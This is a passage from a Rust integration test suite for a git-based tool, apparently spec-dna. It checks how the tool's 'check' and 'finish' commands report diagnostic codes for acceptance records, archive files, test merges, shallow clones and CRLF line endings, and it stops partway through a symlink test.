    assert!(!has(&out, "SD928"), "{out}");
    // The same session with the old hash H1: a new run starts at the new
    // commit, and the brief of that tree is H2.
    r.write(RECORD, &t.replace(&h2, &h1));
    r.commit("the old hash again");
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD928"), "{out}");
}

#[test]
fn a_later_commit_that_edits_the_findings_does_not_move_the_adding_commit() {
    let r = base_flow_sd943_off();
    commit_record(&r, &["acceptor"], "accepted");
    r.write(
        PLAN,
        &PLAN_TEXT.replace("- A slow sensor.", "- A slow sensor, and a slow valve."),
    );
    r.commit("edit the plan");
    // A later commit adds a note to the record. The entry keeps its triple.
    let mut t = r.read(RECORD);
    t.push_str("\n[[finding]]\nacceptor = 1\nseverity = \"note\"\npath = \"src/valves.py\"\ntext = \"A name.\"\n");
    r.write(RECORD, &t);
    r.commit("a note");
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 0, "{out}{err}");
    assert!(!has(&out, "SD928"), "{out}");
}

#[test]
fn check_reports_sd931_for_a_hand_written_agent_of_two_entries() {
    let r = base_flow();
    let t = record_text(&r, &["acceptor"], "accepted");
    r.write(RECORD, &two_entries(&t, "a1b2c3"));
    r.commit("record");
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD931"), "{out}");
}

#[test]
fn a_rejected_record_and_a_code_fix_give_no_sd929_with_check_staged() {
    let r = base_flow();
    commit_record(&r, &["acceptor"], "rejected");
    r.write(CODE, &format!("{CODE_NEW}\n\ndef fixed():\n    pass\n"));
    r.git(&["add", CODE]);
    let (code, out, err) = run(&r, &["check", "--staged"]);
    assert_eq!(code, 0, "{out}{err}");
    assert!(!has(&out, "SD929") && !has(&out, "SD930"), "{out}");
    // The same without `--staged`.
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 0, "{out}{err}");
}

#[test]
fn the_first_acceptor_of_two_can_commit_and_check_gives_no_sd933() {
    let cfg = config("standard", "higher-risk-acceptors = 2\n");
    let r = on_base("0.8.0", &cfg, &higher_risk(INTENT_TEXT));
    let t = record_text(&r, &["acceptor"], "accepted");
    r.write(RECORD, &t);
    r.git(&["add", RECORD]);
    let (code, out, err) = run(&r, &["check", "--staged"]);
    assert_eq!(code, 0, "{out}{err}");
    assert!(!has(&out, "SD933"), "{out}");
}

// check: where the diff deletes the folder, and the branch-born change.

/// The pull request of `finish`, written by hand: the folder is deleted, the
/// delta is applied, and the archive file holds `record`.
fn finished_by_hand(r: &Repo, record: Option<&str>) {
    r.git(&["rm", "-q", "-r", FOLDER]);
    let valves = format!(
        "{VALVES}- **sensor-timeout**: When a sensor gives no value for 60 seconds, the controller SHALL close the valve of its bed.\n"
    );
    r.write(REQ, &valves);
    if let Some(t) = record {
        r.write(ARCHIVE, t);
    }
    r.commit("finish");
}

#[test]
fn a_folder_deleted_with_no_finish_and_no_archive_gives_sd927_also_when_the_base_has_a_record() {
    let r = base_flow();
    commit_record(&r, &["acceptor"], "accepted");
    r.git(&["checkout", "-q", "main"]);
    r.git(&["merge", "-q", "--ff-only", "feature"]);
    origin_head(&r.dir, "main");
    r.git(&["checkout", "-q", "-b", "finish-pr"]);
    // A person deletes the folder with no `finish`: the record stays only in
    // the folder of the base.
    finished_by_hand(&r, None);
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD927"), "{out}");
    assert!(out.contains("the diff adds no archive file"), "{out}");
}

#[test]
fn an_older_archive_file_of_the_slug_in_the_head_does_not_satisfy_sd927() {
    let r = start(&config("standard", ""));
    r.write(ARCHIVE, "format = 1\n");
    r.commit("an earlier record of the same slug");
    r.write("spec-dna.toml", &pin_line("0.8.0", &config("standard", "")));
    change_files(&r, INTENT_TEXT);
    r.commit("plan");
    r.write("spec-dna.toml", &pin_line(VERSION, &config("standard", "")));
    r.write("README.md", "# Project, with the new pin\n");
    r.commit("move the pin");
    origin_head(&r.dir, "feature");
    r.git(&["checkout", "-q", "-b", "finish-pr"]);
    add_code(&r);
    finished_by_hand(&r, None);
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    let line = out.lines().find(|l| l.contains(" SD927 ")).expect("SD927");
    assert!(line.contains("the diff adds no archive file"), "{line}");
    assert!(!line.contains("the head has no archive file"), "{line}");
}

#[test]
fn the_pull_request_of_finish_gives_no_record_code_and_no_sd913() {
    let r = base_flow();
    commit_record(&r, &["acceptor"], "accepted");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
    r.commit("finish");
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 0, "{out}{err}");
    for c in CODES {
        assert!(!has(&out, c), "{c}: {out}");
    }
    assert!(
        !has(&out, "SD913"),
        "the archive path is no path outside the plan: {out}"
    );
}

#[test]
fn a_record_in_the_folder_gives_no_sd913() {
    let r = base_flow();
    commit_record(&r, &["acceptor"], "accepted");
    let (_, out, err) = run(&r, &["check", "--all"]);
    assert!(!has(&out, "SD913"), "{out}{err}");
}

#[test]
fn a_branch_born_change_with_no_record_gives_sd927_beside_sd910() {
    let r = built();
    finished_by_hand(&r, None);
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD927"), "{out}");
    assert!(has(&out, "SD910"), "{out}");
}

#[test]
fn the_archive_file_of_a_finish_in_the_diff_is_read_for_sd929_sd930_and_sd933() {
    // SD929: the code changed after the record.
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    r.write(CODE, &format!("{CODE_NEW}\n\ndef more():\n    pass\n"));
    r.commit("edit the code");
    finished_by_hand(&r, Some(&t));
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD929"), "{out}");
    assert!(
        out.contains("`git revert --no-commit` the commit of `finish`"),
        "{out}"
    );
    // An archive file, after `finish`: the fix has the steps of `git revert --no-commit`.
    let fix = out
        .lines()
        .find(|l| l.starts_with("SD929 fix:"))
        .unwrap_or("");
    assert!(
        fix.contains("`git revert --no-commit` on the commit of `finish`")
            && fix.contains("delete `<folder>/acceptance.toml`"),
        "{out}"
    );
    assert!(!fix.contains("delete the record"), "{out}");
    // SD930: the result is `rejected`.
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "rejected");
    finished_by_hand(&r, Some(&t));
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD930"), "{out}");
    assert!(!has(&out, "SD929"), "{out}");
    // SD933: 1 entry, and the change needs 2.
    let cfg = config("standard", "higher-risk-acceptors = 2\n");
    let r = on_base("0.8.0", &cfg, &higher_risk(INTENT_TEXT));
    let t = commit_record(&r, &["acceptor"], "accepted");
    finished_by_hand(&r, Some(&t));
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD933"), "{out}");
}

#[test]
fn a_markdown_edit_after_the_record_gives_no_sd929_in_the_finish_pull_request() {
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    r.write("README.md", "# Project, edited\n");
    r.commit("edit a Markdown file");
    finished_by_hand(&r, Some(&t));
    let (_, out, err) = run(&r, &["check"]);
    assert!(!has(&out, "SD929"), "{out}{err}");
}

#[test]
fn a_base_commit_that_edits_a_listed_path_makes_the_record_stale_after_main_merges_into_the_branch()
{
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    finished_by_hand(&r, Some(&t));
    // `main` edits a listed path, and `main` merges into the branch. The test
    // merge of a code host is the other way round: see the twin test below.
    r.git(&["checkout", "-q", "main"]);
    r.write(CODE, &format!("# main\n{CODE_OLD}"));
    r.commit("main edits a listed path");
    origin_head(&r.dir, "main");
    r.git(&["checkout", "-q", "feature"]);
    r.git(&["merge", "-q", "-m", "test merge", "main"]);
    let (_, out, err) = run(&r, &["check"]);
    assert!(has(&out, "SD929"), "{out}{err}");
    assert!(
        out.contains("`git revert --no-commit` the commit of `finish`"),
        "{out}"
    );
}

#[test]
fn a_base_commit_to_another_path_leaves_the_record_fresh_after_main_merges_into_the_branch() {
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    finished_by_hand(&r, Some(&t));
    r.git(&["checkout", "-q", "main"]);
    r.write("src/other.py", "y = 2\n");
    r.commit("main edits another path");
    origin_head(&r.dir, "main");
    r.git(&["checkout", "-q", "feature"]);
    r.git(&["merge", "-q", "-m", "test merge", "main"]);
    let (_, out, err) = run(&r, &["check"]);
    assert!(!has(&out, "SD929"), "{out}{err}");
}

/// The test merge that a code host makes for a pull request: `main` moves on
/// with a commit to another path, and `HEAD` is a merge commit of the branch on
/// the new tip of `main`. The first parent is the base, the second parent is the
/// tip of the branch (`Git::branch_tip`). The merge is not done on `main`.
fn in_test_merge(r: &Repo) {
    r.git(&["checkout", "-q", "main"]);
    r.write("README.md", "# Project, main moves on\n");
    r.commit("main moves on");
    origin_head(&r.dir, "main");
    r.git(&["checkout", "-q", "--detach", "main"]);
    r.git(&["merge", "-q", "--no-ff", "-m", "test merge", "feature"]);
}

#[test]
fn the_test_merge_of_a_branch_that_ran_finish_gives_no_sd935_and_no_sd928() {
    let r = base_flow();
    commit_record(&r, &["acceptor"], "accepted");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
    r.commit("finish");
    in_test_merge(&r);
    let (_, out, err) = run(&r, &["check"]);
    assert!(!has(&out, "SD935"), "{out}{err}");
    assert!(!has(&out, "SD928"), "{out}{err}");
}

#[test]
fn a_tick_after_the_record_gives_no_sd928_in_the_test_merge() {
    let r = base_flow();
    commit_record(&r, &["acceptor"], "accepted");
    // The plan changes after the record: a task is added and ticked.
    let plan = r.read(PLAN).replace(
        "## Risks",
        "- [x] t2: A later task that a tick closes.\n\n## Risks",
    );
    r.write(PLAN, &plan);
    r.commit("tick");
    in_test_merge(&r);
    let (_, out, err) = run(&r, &["check"]);
    assert!(!has(&out, "SD928"), "{out}{err}");
}

#[test]
fn a_wrong_brief_in_the_test_merge_names_the_record_commit_of_the_branch() {
    let r = base_flow();
    commit_record(&r, &["acceptor"], "accepted");
    let text = r.read(RECORD);
    let hash = text
        .lines()
        .find_map(|l| l.strip_prefix("brief = \""))
        .unwrap()
        .trim_end_matches('"')
        .to_string();
    r.write(RECORD, &text.replace(&hash, "0123456789abcdef"));
    r.commit("a wrong brief");
    let record_commit = r.git_out(&["rev-parse", "HEAD"]).trim().to_string();
    in_test_merge(&r);
    let merge = r.git_out(&["rev-parse", "HEAD"]).trim().to_string();
    let (_, out, err) = run(&r, &["check"]);
    let line = out
        .lines()
        .find(|l| l.contains(" SD928 "))
        .unwrap_or_else(|| panic!("no SD928 in\n{out}{err}"));
    assert!(line.contains(&record_commit[..12]), "{line}");
    assert!(!line.contains(&merge[..12]), "{line}");
}

#[test]
fn an_archive_with_other_bytes_gives_sd935_in_the_test_merge() {
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    finished_by_hand(&r, Some(&format!("{t}# edited\n")));
    in_test_merge(&r);
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD935"), "{out}");
    // The same bytes give none.
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    finished_by_hand(&r, Some(&t));
    in_test_merge(&r);
    let (_, out, err) = run(&r, &["check"]);
    assert!(!has(&out, "SD935"), "{out}{err}");
}

#[test]
fn a_branch_born_change_with_no_record_gives_sd927_in_the_test_merge() {
    // The branch adds the plan and deletes the folder with no `finish`.
    let r = built();
    finished_by_hand(&r, None);
    in_test_merge(&r);
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD927"), "{out}{err}");
    let sd910 = out
        .lines()
        .find(|l| l.contains(" SD910 "))
        .unwrap_or_else(|| panic!("no SD910 in\n{out}{err}"));
    assert!(sd910.contains("reason 7"), "{sd910}");
}

#[test]
fn a_base_commit_that_edits_a_listed_path_makes_the_record_stale_in_the_test_merge() {
    // The CI order: `main` edits a listed path, and `HEAD` merges the branch.
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    finished_by_hand(&r, Some(&t));
    r.git(&["checkout", "-q", "main"]);
    r.write(CODE, &format!("# main\n{CODE_OLD}"));
    r.commit("main edits a listed path");
    origin_head(&r.dir, "main");
    in_test_merge(&r);
    let (_, out, err) = run(&r, &["check"]);
    assert!(has(&out, "SD929"), "{out}{err}");
    assert!(!has(&out, "SD935"), "{out}{err}");
    assert!(!has(&out, "SD928"), "{out}{err}");
}

#[test]
fn a_base_commit_to_another_path_leaves_the_record_fresh_in_the_test_merge() {
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    finished_by_hand(&r, Some(&t));
    in_test_merge(&r);
    let (_, out, err) = run(&r, &["check"]);
    assert!(!has(&out, "SD929"), "{out}{err}");
    assert!(!has(&out, "SD935"), "{out}{err}");
    assert!(!has(&out, "SD928"), "{out}{err}");
}

#[test]
fn main_merged_into_the_branch_inside_a_test_merge_gives_no_sd935_and_no_sd928() {
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    finished_by_hand(&r, Some(&t));
    // `main` moves on, and the branch merges it: the branch has a merge commit.
    r.git(&["checkout", "-q", "main"]);
    r.write("src/other.py", "y = 2\n");
    r.commit("main moves on");
    origin_head(&r.dir, "main");
    r.git(&["checkout", "-q", "feature"]);
    r.git(&["merge", "-q", "-m", "merge main", "main"]);
    // Then the code host makes the test merge.
    in_test_merge(&r);
    let (_, out, err) = run(&r, &["check"]);
    assert!(!has(&out, "SD935"), "{out}{err}");
    assert!(!has(&out, "SD928"), "{out}{err}");
}

/// An entry that no commit holds is checked against the files of the working
/// tree. With `core.autocrlf` they are CRLF, and `accept --brief` read them as
/// LF from `HEAD`: the same brief (ADR 0019).
#[test]
fn an_uncommitted_entry_is_checked_against_crlf_files_as_lf() {
    let r = base_flow();
    let t = record_text(&r, &["acceptor"], "accepted");
    r.git(&["config", "core.autocrlf", "true"]);
    for path in [INTENT, SPEC, PLAN] {
        let crlf = r.read(path).replace('\n', "\r\n");
        std::fs::write(r.dir.join(path), crlf).unwrap();
        // The refresh of the index that a checkout does: the blob stays LF.
        r.git(&["add", path]);
    }
    assert_eq!(r.git_out(&["status", "--porcelain"]).trim(), "");
    r.write(RECORD, &t);
    let (_, out, err) = run(&r, &["check"]);
    assert!(!has(&out, "SD928"), "{out}{err}");
}

/// `check` and `finish` read the facts of the plan from the same plan: the plan
/// of the branch before the folder goes away. The branch edits `Files` of the
/// plan of the base.
#[test]
fn check_reads_the_plan_facts_from_the_plan_of_the_branch_as_finish_does() {
    let r = base_flow();
    let plan = r
        .read(PLAN)
        .replace(
            "- `src/valves.py`\n- `tests/test_valves.py`\n",
            "- `docs/notes.md`\n",
        )
        .replace("Files: `src/valves.py`. ", "");
    r.write(PLAN, &plan);
    r.commit("the plan lists a document");
    commit_record(&r, &["acceptor"], "accepted");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
    r.commit("finish");
    let (_, out, err) = run(&r, &["check"]);
    assert!(!has(&out, "SD928"), "{out}{err}");
}

/// A depth-1 clone that has no merge base with the base: `check` skips the change
/// checks with a note (0.7 behaviour). The note names the fix.
#[test]
fn a_depth_1_clone_with_no_merge_base_gives_a_note_that_names_fetch_depth() {
    let src = base_flow();
    commit_record(&src, &["acceptor"], "accepted");
    let dst = Repo::empty();
    shallow_clone(&src.dir, &dst.dir, 1);
    let tip = src.git_out(&["rev-parse", "main"]).trim().to_string();
    dst.git(&[
        "fetch",
        "-q",
        "--depth",
        "1",
        "origin",
        &format!("{tip}:refs/remotes/origin/main"),
    ]);
    origin_head(&dst.dir, &tip);
    let (_, out, err) = run(&dst, &["check"]);
    let note = err
        .lines()
        .find(|l| l.contains("no base for the change checks"))
        .unwrap_or_else(|| panic!("no note in\n{out}{err}"));
    assert!(note.contains("fetch-depth: 0"), "{note}");
    assert!(!has(&out, "SD935") && !has(&out, "SD928"), "{out}");
}

#[test]
fn a_shallow_clone_that_cuts_the_history_gives_sd928_that_names_fetch_depth() {
    // With the branch rule, a depth-1 clone with the tip of `main` has no merge
    // base: the tip is the base, and `base..HEAD` is cut.
    let cfg = config(
        "standard",
        "approval = \"branch\"\napprovers = [\"owner@example.org\"]\n",
    );
    let src = on_base("0.8.0", &cfg, INTENT_TEXT);
    commit_record(&src, &["acceptor"], "accepted");
    let dst = Repo::empty();
    shallow_clone(&src.dir, &dst.dir, 1);
    let tip = src.git_out(&["rev-parse", "main"]);
    dst.git(&[
        "fetch",
        "-q",
        "--depth",
        "1",
        "origin",
        &format!("{tip}:refs/remotes/origin/main"),
    ]);
    origin_head(&dst.dir, &tip);
    let (code, out, err) = run(&dst, &["check", "--base", "origin/main"]);
    assert_eq!(code, 1, "{out}{err}");
    let line = out
        .lines()
        .find(|l| l.contains(" SD928 "))
        .unwrap_or_else(|| panic!("no SD928: {out}"));
    assert!(line.contains("fetch-depth: 0"), "{line}");
}

/// A clone of `src` with `depth` commits, and `origin/HEAD` on the first parent
/// of the test merge (the base that CI uses). `src` has the test merge on `HEAD`.
fn shallow_test_merge(src: &Repo, depth: usize) -> Repo {
    let dst = Repo::empty();
    shallow_clone(&src.dir, &dst.dir, depth);
    let base = src.git_out(&["rev-parse", "HEAD^1"]).trim().to_string();
    dst.git(&[
        "fetch",
        "-q",
        "--depth",
        &depth.to_string(),
        "origin",
        &format!("{base}:refs/remotes/origin/main"),
    ]);
    origin_head(&dst.dir, &base);
    dst
}

#[test]
fn a_shallow_clone_of_the_test_merge_gives_sd935_for_an_edited_archive_file() {
    // The history is cut at depth 2 and 3, so the bytes cannot be compared: SD935
    // itself names the cause and the fix. SD928 has no folder record to compare.
    let src = base_flow();
    let t = commit_record(&src, &["acceptor"], "accepted");
    finished_by_hand(&src, Some(&format!("{t}# edited\n")));
    in_test_merge(&src);
    for depth in [2, 3] {
        let dst = shallow_test_merge(&src, depth);
        let (code, out, err) = run(&dst, &["check"]);
        assert_eq!(code, 1, "depth {depth}: {out}{err}");
        let line = out
            .lines()
            .find(|l| l.contains(" SD935 "))
            .unwrap_or_else(|| panic!("depth {depth}: no SD935 in\n{out}{err}"));
        assert!(line.starts_with(ARCHIVE), "{line}");
        assert!(line.contains("fetch-depth: 0"), "depth {depth}: {line}");
        // The archive file is honest here: the fix text must not tell the user
        // to revert it.
        let fix = out
            .lines()
            .find(|l| l.starts_with("SD935 fix: "))
            .unwrap_or_else(|| panic!("depth {depth}: no SD935 fix in\n{out}"));
        assert!(
            fix.contains("Fetch the full history (`fetch-depth: 0`)")
                && fix.contains("Do not change the archive file"),
            "{fix}"
        );
        assert!(!fix.contains("Revert"), "{fix}");
    }
    // At depth 4 the oldest commit of the branch has its parent: the compare
    // runs, and the edit is the finding.
    let dst = shallow_test_merge(&src, 4);
    let (_, out, err) = run(&dst, &["check"]);
    assert!(has(&out, "SD935"), "depth 4: {out}{err}");
    // A full history: the edit is the finding, and an honest `finish` gives none.
    let (_, out, err) = run(&src, &["check"]);
    let line = out
        .lines()
        .find(|l| l.contains(" SD935 "))
        .unwrap_or_else(|| panic!("no SD935 in\n{out}{err}"));
    assert!(!line.contains("fetch-depth"), "{line}");
    // The normal fix text stays.
    let fix = out.lines().find(|l| l.starts_with("SD935 fix: ")).unwrap();
    assert!(fix.contains("Revert the edit"), "{fix}");
    let honest = base_flow();
    commit_record(&honest, &["acceptor"], "accepted");
    let (code, out, err) = run(&honest, &["finish", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
    honest.commit("finish");
    in_test_merge(&honest);
    let (_, out, err) = run(&honest, &["check"]);
    assert!(!has(&out, "SD935"), "{out}{err}");
    assert!(!out.contains("fetch-depth"), "{out}{err}");
}

/// A known limit, pinned so that a later change is seen (docs/diagnostics.md,
/// "does not prove"): on a test merge, the base must be the commit that the merge
/// was made on. With an older base, the commits of `main` are commits of the
/// branch, and the compare of the archive file finds no folder record.
#[test]
fn an_older_base_on_the_test_merge_reads_the_main_commits_as_branch_commits() {
    let r = base_flow();
    commit_record(&r, &["acceptor"], "accepted");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
    r.commit("finish");
    in_test_merge(&r);
    // The default base gives no finding.
    let (_, out, err) = run(&r, &["check"]);
    assert!(!has(&out, "SD935"), "{out}{err}");
    // `origin/HEAD` on the commit where the branch forked: an older base, and a
    // false SD935.
    let fork = r
        .git_out(&["merge-base", "HEAD^1", "HEAD^2"])
        .trim()
        .to_string();
    origin_head(&r.dir, &fork);
    let (_, out, err) = run(&r, &["check"]);
    assert!(has(&out, "SD935"), "known limit: {out}{err}");
}

// check: SD935 for the bytes of an archive file that the diff adds.

#[test]
fn an_archive_file_with_other_bytes_than_the_folder_record_gives_sd935() {
    // The bytes differ by one line.
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    finished_by_hand(&r, Some(&format!("{t}# edited\n")));
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    let line = out.lines().find(|l| l.contains(" SD935 ")).expect("SD935");
    assert!(line.starts_with(ARCHIVE), "{line}");
    // The same bytes give none.
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    finished_by_hand(&r, Some(&t));
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 0, "{out}{err}");
    assert!(!has(&out, "SD935"), "{out}");
}

#[test]
fn a_later_commit_that_edits_the_archive_file_that_the_branch_added_gives_sd935() {
    // The branch adds the plan and the record, runs `finish`, and then a commit
    // edits the archive file.
    let r = built();
    commit_record(&r, &["acceptor"], "accepted");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
    r.commit("finish");
    let (_, out, err) = run(&r, &["check"]);
    assert!(!has(&out, "SD935"), "{out}{err}");
    r.write(ARCHIVE, &format!("{}# edited\n", r.read(ARCHIVE)));
    r.commit("edit the archive file");
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD935"), "{out}");
}

#[test]
fn an_archive_file_with_no_record_in_any_folder_gives_sd935() {
    // The record was never in the folder: a person wrote the archive file.
    let r = base_flow();
    let t = record_text(&r, &["acceptor"], "accepted");
    finished_by_hand(&r, Some(&t));
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    let line = out.lines().find(|l| l.contains(" SD935 ")).expect("SD935");
    assert!(line.starts_with(ARCHIVE), "{line}");
}

// check: SD935.

fn with_archive_on_the_base(profile: &str) -> Repo {
    let r = start(&config(profile, ""));
    r.write(".spec-dna/accepted/old-change.toml", "format = 1\n");
    r.commit("an archive file");
    origin_head(&r.dir, "feature");
    r
}

#[test]
fn a_diff_that_edits_or_deletes_an_archive_file_gives_sd935() {
    let r = with_archive_on_the_base("standard");
    r.write(
        ".spec-dna/accepted/old-change.toml",
        "format = 1\n# edited\n",
    );
    r.commit("edit an archive file");
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD935"), "{out}");
    let r = with_archive_on_the_base("standard");
    r.git(&["rm", "-q", ".spec-dna/accepted/old-change.toml"]);
    r.commit("delete an archive file");
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD935"), "{out}");
}

#[test]
fn a_diff_that_adds_an_archive_file_gives_no_sd935_and_lite_gives_none() {
    let r = with_archive_on_the_base("standard");
    r.write(".spec-dna/accepted/new-change.toml", "format = 1\n");
    r.commit("add an archive file");
    let (_, out, err) = run(&r, &["check"]);
    assert!(!has(&out, "SD935"), "{out}{err}");
    // `lite`: each code is off.
    let r = with_archive_on_the_base("lite");
    r.write(
        ".spec-dna/accepted/old-change.toml",
        "format = 1\n# edited\n",
    );
    r.commit("edit an archive file");
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 0, "{out}{err}");
    assert!(!has(&out, "SD935"), "{out}");
}

// check: a project that does not use the record.

#[test]
fn in_lite_check_gives_no_record_code_for_a_deleted_folder_and_a_born_change() {
    let r = built_with(&config("lite", ""), INTENT_TEXT);
    finished_by_hand(&r, None);
    let (_, out, err) = run(&r, &["check"]);
    for c in CODES {
        assert!(!has(&out, c), "{c}: {out}{err}");
    }
    let r = on_base("0.8.0", &config("lite", ""), INTENT_TEXT);
    finished_by_hand(&r, None);
    let (_, out, err) = run(&r, &["check"]);
    for c in CODES {
        assert!(!has(&out, c), "{c}: {out}{err}");
    }
}

#[test]
fn a_plan_of_an_older_pin_on_the_base_gives_no_record_code_when_the_folder_is_deleted() {
    let r = on_base("0.7.1", &config("standard", ""), INTENT_TEXT);
    finished_by_hand(&r, None);
    let (_, out, err) = run(&r, &["check"]);
    for c in CODES {
        assert!(!has(&out, c), "{c}: {out}{err}");
    }
}

// CRLF (ADR 0019): with `core.autocrlf = true` the working tree has CRLF, and
// git has LF. The record is the same record, so no check reads an edit in it.

/// Sets `core.autocrlf` and writes the record of the folder with CRLF on disk.
/// `git status` stays clean, as it is with a checkout of `autocrlf`.
fn crlf_record(r: &Repo, text: &str) {
    r.git(&["config", "core.autocrlf", "true"]);
    std::fs::write(r.dir.join(RECORD), text.replace('\n', "\r\n")).unwrap();
    // The refresh of the index that a checkout does: the blob stays the LF blob.
    r.git(&["add", "-A"]);
    assert_eq!(r.git_out(&["status", "--porcelain"]).trim(), "");
}

#[test]
fn finish_writes_the_archive_with_lf_when_the_record_has_crlf_on_disk() {
    let r = built();
    let text = commit_record(&r, &["acceptor"], "accepted");
    crlf_record(&r, &text);
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
    let bytes = std::fs::read(r.dir.join(ARCHIVE)).unwrap();
    assert!(!bytes.contains(&b'\r'), "the archive has a CR");
    assert_eq!(bytes, text.as_bytes());
    r.commit("finish");
    let (_, out, err) = run(&r, &["check"]);
    assert!(!has(&out, "SD935"), "{out}{err}");
}

#[test]
fn the_compare_of_the_record_and_its_archive_reads_crlf_as_lf() {
    // An archive file with CRLF on disk, and the record with LF in git.
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    r.git(&["config", "core.autocrlf", "true"]);
    finished_by_hand(&r, Some(&t.replace('\n', "\r\n")));
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 0, "{out}{err}");
    assert!(!has(&out, "SD935"), "{out}");
    // A real edit still gives SD935 with CRLF.
    let r = base_flow();
    let t = commit_record(&r, &["acceptor"], "accepted");
    r.git(&["config", "core.autocrlf", "true"]);
    finished_by_hand(&r, Some(&format!("{t}# edited\n").replace('\n', "\r\n")));
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD935"), "{out}");
}

// check: a path of the diff is an archive file only if it is in the archive
// folder (the same filter that the writer of the path uses).

/// A change that ran `finish`, and a later commit that moves the archive file.
fn finish_then_move_archive(config_text: &str, to: &str) -> Repo {
    let r = on_base("0.8.0", config_text, INTENT_TEXT);
    commit_record(&r, &["acceptor"], "accepted");
    let (code, out, err) = run(&r, &["finish", SLUG]);
    assert_eq!(code, 0, "{out}{err}");
    r.commit("finish");
    std::fs::create_dir_all(r.dir.join(to).parent().unwrap()).unwrap();
    r.git(&["mv", ARCHIVE, to]);
    r.commit("move the archive file");
    r
}

#[test]
fn an_archive_file_that_a_commit_moves_out_of_the_folder_gives_sd927_and_sd935() {
    for to in ["notes/valve-timeout.toml", "keep/valve-timeout.txt"] {
        let r = finish_then_move_archive(&config("standard", ""), to);
        let (code, out, err) = run(&r, &["check"]);
        assert_eq!(code, 1, "{to}: {out}{err}");
        assert!(has(&out, "SD927"), "{to}: {out}");
        let line = out.lines().find(|l| l.contains(" SD935 ")).expect("SD935");
        assert!(line.starts_with(to), "{to}: {line}");
        assert!(line.contains(".spec-dna/accepted"), "{to}: {line}");
        // The diff has no archive file now, so the other record codes are silent.
        assert!(!has(&out, "SD929"), "{to}: {out}");
    }
}

#[test]
fn a_moved_archive_file_still_gives_sd927_when_sd935_is_off() {
    let off = config_with("standard", "", "SD935 = \"off\"\n");
    let r = finish_then_move_archive(&off, "notes/valve-timeout.toml");
    let (code, out, err) = run(&r, &["check"]);
    assert_eq!(code, 1, "{out}{err}");
    assert!(has(&out, "SD927"), "{out}");
    assert!(!has(&out, "SD935"), "{out}");
}

#[test]
fn a_file_outside_the_archive_folder_is_no_archive_file_and_sd927_stays() {
    // A person deletes the folder with no `finish` and adds a file that is no
    // record. With SD935 off, SD927 still reports the missing archive file.
    for rules in ["", "SD935 = \"off\"\n"] {
        let r = on_base("0.8.0", &config_with("standard", "", rules), INTENT_TEXT);
        r.write("src/valve-timeout", "not a record\n");
        finished_by_hand(&r, None);
        let (code, out, err) = run(&r, &["check"]);
        assert_eq!(code, 1, "{out}{err}");
        assert!(has(&out, "SD927"), "{out}");
        assert!(
            !out.contains("the archive file `src/valve-timeout`"),
            "{out}"
        );
        assert!(!has(&out, "SD935"), "no archive file moved: {out}");
    }
}

#[cfg(unix)]
#[test]
fn a_link_in_the_diff_is_never_read_for_a_moved_archive_file() {
    use std::os::unix::fs::symlink;
    // The folder is deleted with no `finish`. The diff adds a link to a big
    // sparse file, a link to a folder, and the archive file moved to a plain
    // path. The check reads no link, and it still finds the moved file.
    let r = base_flow();
